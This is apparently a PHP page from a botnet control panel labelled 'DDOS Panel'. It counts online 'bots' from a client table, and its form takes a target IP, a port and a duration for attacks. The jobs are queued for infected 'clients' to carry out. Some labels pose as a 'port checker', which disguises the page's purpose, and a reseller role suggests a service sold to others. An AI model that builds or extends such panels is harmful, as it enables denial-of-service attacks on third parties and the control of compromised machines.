<?php
if ($_SESSION['role'] == "Reseller") {
    header("location: ./?page=reseller-licenses");
    die();
}
?>

<div class="p-4 bg-[#09090d] block lg:mt-1.5">
    <div class="mb-1 w-full bg-[#0f0f17] rounded-xl p-6">
        <?php require '../app/layout/breadcrumb.php'; ?>
        <h1 class="text-xl font-semibold text-white-900 sm:text-2xl mb-2">DDOS Panel</h1>
        <p class="text-xs text-gray-500 mb-6">Self Explanatory.</p>

        <!-- Statistics Card -->
        <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-4 mb-6">
            <div class="flex items-center justify-between">
                <div>
                    <p class="text-xs text-gray-400">Bots Online</p>
                    <p class="text-2xl font-bold text-green-500" id="botsOnline">
                        <?php
                        $query = misc\mysql\query("select admin from accounts where username = ?", [$_SESSION['username']]);
                        $row = mysqli_fetch_array($query->result);
                        $isAdmin = ($row['admin'] == 1);
                        
                        if ($isAdmin) {
                            $clientQuery = misc\mysql\query("SELECT * FROM `udlogger_clients` ORDER BY `id` DESC");
                        } else {
                            $clientQuery = misc\mysql\query("SELECT * FROM `udlogger_clients` WHERE `owner_id` = ? ORDER BY `id` DESC", [$_SESSION['ownerid']]);
                        }
                        
                        $onlineCount = 0;
                        $currentTime = time();
                        
                        if ($clientQuery->num_rows > 0) {
                            while ($dbRow = mysqli_fetch_assoc($clientQuery->result)) {
                                // Determine status based on last_seen (same logic as clients tab)
                                $timeDiff = $currentTime - $dbRow['last_seen'];
                                if ($timeDiff < 300) { // Less than 5 minutes = online
                                    $onlineCount++;
                                }
                            }
                        }
                        
                        echo $onlineCount;
                        ?>
                    </p>
                </div>
                <i class="lni lni-users text-green-500 text-2xl"></i>
            </div>
        </div>

        <div class="grid grid-cols-1 lg:grid-cols-2 gap-6">
            <!-- Submit Port Check Form -->
            <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-6">
                <h3 class="text-white font-medium mb-4 flex items-center">
                    <i class="lni lni-plus mr-2 text-blue-500"></i> Submit Attack
                </h3>
                <form method="post" class="space-y-4">
                    <div>
                        <label class="block text-sm text-gray-400 mb-2">IP Address</label>
                        <input type="text" name="ip" placeholder="e.g., 192.168.1.1" required
                            class="w-full px-4 py-2 bg-[#0f0f17] border border-gray-700 rounded-lg text-white focus:outline-none focus:border-blue-500">
                    </div>
                    <div>
                        <label class="block text-sm text-gray-400 mb-2">Port</label>
                        <input type="number" name="port" placeholder="e.g., 80" min="1" max="65535" required
                            class="w-full px-4 py-2 bg-[#0f0f17] border border-gray-700 rounded-lg text-white focus:outline-none focus:border-blue-500">
                    </div>
                    <div>
                        <label class="block text-sm text-gray-400 mb-2">Duration (seconds)</label>
                        <input type="number" name="duration" placeholder="e.g., 30" min="10" max="60" value="30" required
                            class="w-full px-4 py-2 bg-[#0f0f17] border border-gray-700 rounded-lg text-white focus:outline-none focus:border-blue-500">
                        <p class="text-xs text-gray-500 mt-1">How long to continuously attack (10-60 seconds)</p>
                    </div>
                    <button type="submit" name="submit_check"
                        class="w-full px-4 py-2 bg-blue-600 hover:bg-blue-700 text-white rounded-lg font-medium transition">
                        Submit Check
                    </button>
                </form>
            </div>

            <!-- Recent Checks -->
            <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-6">
                <h3 class="text-white font-medium mb-4 flex items-center">
                    <i class="lni lni-list mr-2 text-green-500"></i> Recent Checks
                </h3>
                <div class="overflow-x-auto">
                    <table class="w-full text-sm text-left text-gray-400">
                        <thead class="text-xs text-gray-500 uppercase bg-[#0f0f17]">
                            <tr>
                                <th class="px-4 py-3 text-white">IP:Port</th>
                                <th class="px-4 py-3">Status</th>
                                <th class="px-4 py-3">Duration</th>
                                <th class="px-4 py-3">Ends At</th>
                            </tr>
                        </thead>
                        <tbody id="recentChecksBody">
                            <?php
                            $query = misc\mysql\query("SELECT ip, port, status, duration_seconds, end_time, created_at FROM port_checks ORDER BY created_at DESC LIMIT 10");
                            if ($query->num_rows > 0) {
                                while ($row = mysqli_fetch_array($query->result)) {
                                    $statusClass = $row['status'] == 'online' ? 'text-green-400' : ($row['status'] == 'offline' ? 'text-red-400' : ($row['status'] == 'completed' ? 'text-gray-400' : 'text-yellow-400'));
                                    $statusText = $row['status'] == 'online' ? 'Online' : ($row['status'] == 'offline' ? 'Offline' : ($row['status'] == 'completed' ? 'Completed' : 'Pending'));
                                    $endTime = strtotime($row['end_time']);
                                    $isExpired = $endTime < time();
                                    $endTimeDisplay = $isExpired ? 'Expired' : date('M j, H:i', $endTime);
                                    $durationDisplay = $row['duration_seconds'] >= 60 ? floor($row['duration_seconds'] / 60) . ' min' : $row['duration_seconds'] . ' sec';
                                    echo '<tr>
                                        <td class="px-4 py-3">' . htmlspecialchars($row['ip'] . ':' . $row['port']) . '</td>
                                        <td class="px-4 py-3 ' . $statusClass . '">' . $statusText . '</td>
                                        <td class="px-4 py-3">' . $durationDisplay . '</td>
                                        <td class="px-4 py-3">' . $endTimeDisplay . '</td>
                                    </tr>';
                                }
                            } else {
                                echo '<tr><td colspan="4" class="px-4 py-4 text-center text-gray-600">No checks submitted yet</td></tr>';
                            }
                            ?>
                        </tbody>
                    </table>
                </div>
            </div>
        </div>
    </div>
</div>

<?php
if (isset($_POST['submit_check'])) {
    $ip = trim($_POST['ip']);
    $port = intval($_POST['port']);
    $duration = intval($_POST['duration']);
    
    // Validate IP
    if (!filter_var($ip, FILTER_VALIDATE_IP)) {
        echo '<script>alert("Invalid IP address!");</script>';
    } elseif ($port < 1 || $port > 65535) {
        echo '<script>alert("Invalid port number! Must be between 1 and 65535.");</script>';
    } elseif ($duration < 10 || $duration > 60) {
        echo '<script>alert("Invalid duration! Must be between 10 and 60 seconds.");</script>';
    } else {
        // Calculate end time
        $endTime = date('Y-m-d H:i:s', strtotime("+$duration seconds"));
        // Insert into database
        $stmt = misc\mysql\query("INSERT INTO port_checks (ip, port, duration_seconds, end_time, status, created_at) VALUES (?, ?, ?, ?, 'pending', NOW())", [$ip, $port, $duration, $endTime]);
        echo '<script>alert("Attack submitted! Clients will perform for ' . $duration . ' seconds.");</script>';
        echo '<script>window.location.href="?page=port-checker";</script>';
    }
}
?>
